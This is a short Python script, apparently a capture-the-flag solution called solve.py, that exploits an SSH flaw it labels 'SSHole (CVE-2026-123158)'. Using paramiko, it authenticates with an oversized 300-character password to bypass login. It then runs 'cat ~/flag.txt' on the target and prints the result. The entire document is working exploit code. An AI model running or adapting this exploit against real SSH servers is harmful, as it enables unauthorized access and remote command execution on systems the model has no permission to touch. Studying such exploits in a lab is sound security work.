#!/usr/bin/env python3
"""SSHole (CVE-2026-123158) : usage solve.py <host> <port> [user]"""
import sys
import paramiko

host, port = sys.argv[1], int(sys.argv[2])
user = sys.argv[3] if len(sys.argv) > 3 else "kevin"

t = paramiko.Transport((host, port))
t.start_client()
print("bannière :", t.remote_version)
t.auth_password(user, "A" * 300)
c = t.open_session()
c.exec_command("cat ~/flag.txt")
print(c.makefile().read().decode().strip())
t.close()
